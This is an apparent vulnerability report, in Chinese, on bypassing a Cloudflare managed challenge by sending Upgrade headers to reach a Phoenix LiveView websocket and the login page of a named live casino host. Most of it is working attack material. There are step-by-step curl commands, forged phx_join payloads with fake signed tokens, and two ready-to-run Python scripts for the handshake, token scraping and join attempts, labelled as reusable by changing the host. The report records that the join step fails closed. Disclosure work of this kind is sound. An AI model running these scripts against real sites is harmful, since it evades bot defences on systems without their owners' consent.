# Cloudflare managed challenge 不拦 Upgrade 头 → LiveView socket 匿名可达（join 门 fail-closed）

## 前置条件
- 目标 zone 对普通请求施加 Cloudflare managed challenge（判据 S1：403 + `Cf-Mitigated: challenge` + "Just a moment..."）。
- 源站为 Phoenix/LiveView（`/live/websocket` + `/live/longpoll` 路由存在，HTTP server 为 Bandit）。
- 完全匿名：无需账号/凭据/cookie。
- 工具：curl（必须 `--http1.1 --noproxy '*'`）+ 自写 raw TLS WebSocket 客户端（文末脚本）。
- 本环境证据落盘：tasks/127/i25182/{probe1.log, probe3.log, bodies/*, wsraw.py, fresh_probe.py}。

## S1 基线：challenge 在位（对照用）
```bash
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
curl -sk -i --http1.1 --noproxy '*' -A "$UA" https://TARGET/login
```
预期：`HTTP/1.1 403` / `Content-Length: 5846` / `Cf-Mitigated: challenge` / `<title>Just a moment...</title>`。
→ 证明该 zone 默认对普通请求施加 managed challenge。

## S2 绕过：Upgrade 头穿透到 WebSocket
```bash
curl -sk -i --http1.1 --noproxy '*' -A "$UA" \
  -H 'Connection: Upgrade' -H 'Upgrade: websocket' \
  -H 'Sec-WebSocket-Version: 13' -H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' \
  https://TARGET/live/websocket?vsn=2.0.0
```
预期：`HTTP/1.1 101 Switching Protocols` / `upgrade: websocket` / `server: cloudflare`，**无 cf-mitigated**；
连接保持（实测 25s 零服务端帧——客户端不发心跳就不被踢）。
→ CF 对 WS 升级请求不施加 managed challenge，匿名穿过边缘。

## S3 证明 101 背后是源站 socket（h2c 信道探针）
```bash
curl -sk -i --http1.1 --noproxy '*' -H 'Connection: Upgrade' -H 'Upgrade: h2c' \
  https://TARGET/live/websocket?vsn=2.0.0
```
预期：`HTTP/1.1 400` / `Content-Length: 50` / 正文为源站 Bandit 固定文本：
`'connection' header must contain 'upgrade', got []`
两次调用 body 逐字节相同（SHA16=88009572556d7b58）且 `x-request-id` 各异 → 源站应用层 handler 在环，非边缘伪造页。
（响应头带源站注入的 `CSP: connect-src 'none'`，进一步佐证。）

**加证（同一证据集）**：`GET /login` 带 `Connection: Upgrade + Upgrade: h2c` 同样**免 challenge**，直接 `200 OK`
并下发匿名会话 `Set-Cookie: _casinoportal_flask_key=SFMyNTY.<REDACTED>`（Fermo/Phoenix 签名会话）。
→ 绕过针对「Upgrade 头」本身，不只 WS 路径；普通 HTML 页面同穿。

## S4 longpoll 传输端点同样匿名可达
```bash
curl -sk -i --http1.1 --noproxy '*' -H 'Accept: application/json' \
  -H 'Origin: https://TARGET' https://TARGET/live/longpoll?vsn=2.0.0
```
预期：`HTTP/1.1 406 Not Acceptable` / 16B / `Content-Type: application/json; charset=utf-8` / `["Not Acceptable"]`（源站 handler，带 x-request-id）。
`Accept: */*` 时 → `302` / 73B / `location: /login#`（SHA16=f2dc2e4348e2047d）。
→ 响应随 Accept 头分叉，是应用逻辑而非统一拦截页。

## S5 事件层 join 门（fail-closed，勿夸大）
101 之后按 LiveView v2 协议投 phx_join（session/static 取自 **2 秒内** fresh `/login` 页的
`data-phx-session` / `data-phx-static`，`_csrf_token` 取 `<meta name="csrf-token">`，topic=`lv:phx-<页面id>`）：

```json
["1","1","lv:phx-XXX","phx_join",{"session":"<data-phx-session>","static":"<data-phx-static>",
 "url":"https://TARGET/login","params":{"_csrf_token":"<meta csrf-token>"}}]
```

五种输入全部返回同一回复，无 close(1008/1006)、无踢线、零分辨力：
- 40min 前的匿名页 token；② 空串；③ 伪签名 token；
- fresh token + 匹配 topic；⑤ fresh token + 错 topic。

```json
["1","1","lv:phx-XXX","phx_reply",{"status":"error","response":{"reason":"stale"}}]
```

→ join 未成功即无 channel 可 push，**不能匿名订阅任何事件/读业务数据**。本漏洞止步 socket 传输层。
（注意：能收到 `reason=stale` 的 phx_reply 反过来证明 101 对端是真实 LiveView 服务端——
边缘伪造的 101 不可能回 LiveView 语义错误码。）

## 失败时的常见原因
- 走了本机代理或 HTTP/2：必须 `--http1.1 --noproxy '*'`（h2 下 Upgrade 头语义不同；平台出口代理会破坏 upgrade 链）。
- UA 为空/可疑：带真实浏览器 UA，否则可能被边缘其它规则拦，污染对照。
- `Sec-WebSocket-Key` 必须为合法 16 字节 base64（样例 key 即 RFC 6455 示例值，对应 accept 固定为 s3pPLMBiTxaQ9kYGzzhZRbK+xOo=）。
- join 全部 stale 是**预期结果**：LiveView session token 签名+时效绑定，匿名页 fresh token 也过不了 join 门（fail-closed 设计）。想拿事件层必须先解决 join 鉴权，不要在传输层重复试。
- 判「边缘放行 vs 源站无鉴权」：对源站 IP 直连复测同一路径可拆分两段责任。

## 复用脚本（本环境原文，改 HOST 即用）
### wsraw.py —— raw TLS WebSocket 客户端（握手/发帧/收帧/PING-PONG 全自实现，无第三方依赖）
```python
import socket, ssl, os, sys, json, base64, time, hashlib
sys.path.insert(0,'.')
from tokens import SESSION, STATIC, CSRF   # 由 fresh_probe.py 生成

HOST="beta.bitcasino.io"; PORT=443
UA=os.environ.get("ARTEX_UA","")
PATH="/live/websocket?vsn=2.0.0"
KEY=base64.b64encode(os.urandom(16)).decode()

def recv_until(sock, want=b"\r\n\r\n", tmo=10):
    sock.settimeout(tmo); buf=b""
    while want not in buf:
        try: c=sock.recv(4096)
        except socket.timeout: break
        if not c: break
        buf+=c
    return buf

def ws_send(sock, text):
    data=text.encode()
    hdr=bytearray([0x81])
    L=len(data)
    if L<126: hdr.append(0x80|L)
    elif L<65536: hdr.append(0x80|126); hdr+=L.to_bytes(2,'big')
    else: hdr.append(0x80|127); hdr+=L.to_bytes(8,'big')
    mask=os.urandom(4); hdr+=mask
    masked=bytes(b^mask[i%4] for i,b in enumerate(data))
    sock.sendall(bytes(hdr)+masked)

def ws_recv(sock, tmo=10):
    sock.settimeout(tmo)
    try: b=sock.recv(2)
    except socket.timeout: return ("TIMEOUT",None)
    if not b: return ("CLOSED",None)
    op=b[0]&0x0f; ln=b[1]&0x7f
    if ln==126: ln=int.from_bytes(sock.recv(2),'big')
    elif ln==127: ln=int.from_bytes(sock.recv(8),'big')
    payload=b""
    while len(payload)<ln:
        c=sock.recv(ln-len(payload))
        if not c: break
        payload+=c
    if op==0x8:
        code=int.from_bytes(payload[:2],'big') if len(payload)>=2 else None
        return ("CLOSE", (code, payload[2:].decode('utf-8','replace')))
    if op==0x9: return ("PING", payload)
    return ("DATA", payload.decode('utf-8','replace'))

def connect_and_join(tag, payload_obj, query=""):
    print(f"\n######### {tag} path={PATH}{query}", flush=True)
    raw=socket.create_connection((HOST,PORT),timeout=15)
    ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
    s=ctx.wrap_socket(raw, server_hostname=HOST)
    req=(f"GET {PATH}{query} HTTP/1.1\r\nHost: {HOST}\r\nUpgrade: websocket\r\n"
         f"Connection: Upgrade\r\nSec-WebSocket-Key: {KEY}\r\nSec-WebSocket-Version: 13\r\n"
         f"Origin: https://{HOST}\r\nUser-Agent: {UA}\r\nAccept-Language: en-US,en;q=0.9\r\n\r\n")
    s.sendall(req.encode())
    resp=recv_until(s)
    head=resp.split(b"\r\n\r\n")[0].decode('utf-8','replace')
    print("HANDSHAKE:", head.split("\r\n")[0], flush=True)
    if "101" not in head.split("\r\n")[0]:
        print("  full:", head[:800]); s.close(); return
    frame=json.dumps(payload_obj, separators=(',',':'))
    print("SEND_JOIN:", frame[:400], flush=True)
    ws_send(s, frame)
    t0=time.time(); n=0
    while time.time()-t0 < 12:
        kind,val=ws_recv(s, max(1,12-(time.time()-t0)))
        print(f"  FRAME[{n}] {kind}: {repr(val)[:600]}" if kind=="DATA" else f"  {kind}: {repr(val)[:300]}", flush=True)
        n+=1
        if kind in ("TIMEOUT","CLOSED"): break
        if kind=="PING":
            b=val; hdr=bytearray([0x8A]); L=len(b)
            if L<126: hdr.append(0x80|L)
            mask=os.urandom(4); hdr+=mask
            s.sendall(bytes(hdr)+bytes(x^mask[i%4] for i,x in enumerate(b)))
        if n>=6: break
    s.close()
    print("  (socket closed)", flush=True)

# join 载体三连：匿名真实 token / 空串 / 伪签名（改 phxid 与 tokens 即可复测）
phxid="phx-XXXXXXXXXXXXXXXX"
CH=f"lv:{phxid}"
join_anon=["1","1",CH,"phx_join",{"session":SESSION,"static":STATIC,
   "url":"https://beta.bitcasino.io/login","params":{"_csrf_token":CSRF,"theme":"light","reconnect_recovery":{}}}]
join_empty=["1","1",CH,"phx_join",{"session":"","static":"","url":"https://beta.bitcasino.io/login","params":{"_csrf_token":CSRF}}]
join_forged=["1","1",CH,"phx_join",{"session":"SFMyNTY.g2gDaAJhBXQAAAAIZm9yZ2VkZ2dn","static":"SFMyNTY.g2gDaAJhBXQAAAADZm9yZ2Vk","url":"https://beta.bitcasino.io/login","params":{"_csrf_token":CSRF}}]
connect_and_join("ANON_LOGIN_SESSION", join_anon)
```

### fresh_probe.py —— 取 fresh join token 并立即 WS join（对 topic / 错 topic 两格）
```python
import subprocess, re, os, sys, json, base64, socket, ssl, time
sys.path.insert(0,'.')
UA=os.environ.get("ARTEX_UA","")
HOST="beta.bitcasino.io"
jar=os.path.abspath("cookies.txt")
if os.path.exists(jar): os.remove(jar)
# STEP A: fresh /login over h1.1 with h2c upgrade headers（同时验证 Upgrade 头免 challenge）
cmd=["curl","-sk","-D","bodies/fresh_login.hdr","-o","bodies/fresh_login.body","--http1.1","--noproxy","*",
     "-H","Connection: Upgrade","-H","Upgrade: h2c","-c",jar,"--connect-timeout","12","--max-time","25",
     "-A",UA,"-w","STATUS=%{http_code} SIZE=%{size_download}",
     "https://beta.bitcasino.io/login"]
r=subprocess.run(cmd,capture_output=True,text=True)
print("STEP_A:", r.stdout.strip(), r.stderr.strip()[:200])
body=open("bodies/fresh_login.body",encoding="utf-8",errors="replace").read()
sid=re.search(r'data-phx-session="([^"]+)"', body)
sta=re.search(r'data-phx-static="([^"]+)"', body)
did=re.search(r'<div id="(phx-[A-Za-z0-9]+)" data-phx-main', body)
csr=re.search(r'<meta content="([^"]+)" name="csrf-token"', body)
if not all([sid,sta,did,csr]):
    sys.exit(1)
SESS,STAT,PHXID,CSRF = sid.group(1), sta.group(1), did.group(1), csr.group(1)
open("fresh_tokens.py","w").write(f"SESSION={SESS!r}\nSTATIC={STAT!r}\nPHXID={PHXID!r}\nCSRF={CSRF!r}\n")

# STEP B: immediate WS join with fresh tokens
KEY=base64.b64encode(os.urandom(16)).decode()
def ws_join(tag, topic):
    raw=socket.create_connection((HOST,443),timeout=15)
    ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
    s=ctx.wrap_socket(raw,server_hostname=HOST)
    req=(f"GET /live/websocket?vsn=2.0.0 HTTP/1.1\r\nHost: {HOST}\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n"
         f"Sec-WebSocket-Key: {KEY}\r\nSec-WebSocket-Version: 13\r\nOrigin: https://{HOST}\r\n"
         f"User-Agent: {UA}\r\nAccept-Language: en-US,en;q=0.9\r\n\r\n")
    s.sendall(req.encode()); s.settimeout(10); resp=b""
    while b"\r\n\r\n" not in resp:
        c=s.recv(4096)
        if not c: break
        resp+=c
    print("HANDSHAKE:", resp.split(b"\r\n")[0].decode('utf-8','replace'))
    payload=["2","2",topic,"phx_join",{"session":SESS,"static":STAT,"url":"https://beta.bitcasino.io/login",
        "params":{"_csrf_token":CSRF,"reconnect_recovery":{},"theme":"light"}}]
    frame=json.dumps(payload,separators=(',',':'))
    data=frame.encode(); hdr=bytearray([0x81])
    L=len(data)
    if L<126: hdr.append(0x80|L)
    elif L<65536: hdr.append(0x80|126); hdr+=L.to_bytes(2,'big')
    else: hdr.append(0x80|127); hdr+=L.to_bytes(8,'big')
    mask=os.urandom(4); hdr+=mask
    s.sendall(bytes(hdr)+bytes(b^mask[i%4] for i,b in enumerate(data)))
    t0=time.time(); n=0
    while time.time()-t0<14:
        s.settimeout(max(1,14-(time.time()-t0)))
        try: b=s.recv(2)
        except socket.timeout:
            print("  TIMEOUT (no more frames)"); break
        if not b: print("  CLOSED"); break
        op=b[0]&0x0f; ln=b[1]&0x7f
        if ln==126: ln=int.from_bytes(s.recv(2),'big')
        elif ln==127: ln=int.from_bytes(s.recv(8),'big')
        pl=b""
        while len(pl)<ln:
            c=s.recv(ln-len(pl));
            if not c: break
            pl+=c
        if op==0x8:
            code=int.from_bytes(pl[:2],'big') if len(pl)>=2 else None
            print(f"  CLOSE code={code} reason={pl[2:].decode('utf-8','replace')!r}"); break
        if op==0x9:
            continue
        print(f"  FRAME[{n}]", pl.decode('utf-8','replace')[:600]); n+=1
        if n>=5: break
    s.close()
ws_join("B_fresh_tokens_matchid", f"lv:{PHXID}")
time.sleep(9)
ws_join("C_fresh_tokens_bogus_topic", "lv:phx-BOGUSBOGUSID00000")
```

## 影响定级依据
仅突破 CF managed challenge 使 LiveView 传输层匿名可交互；业务事件层仍 fail-closed
（未取得任何业务数据），与同项目 finding 9952（扩展名旁路，medium）同档。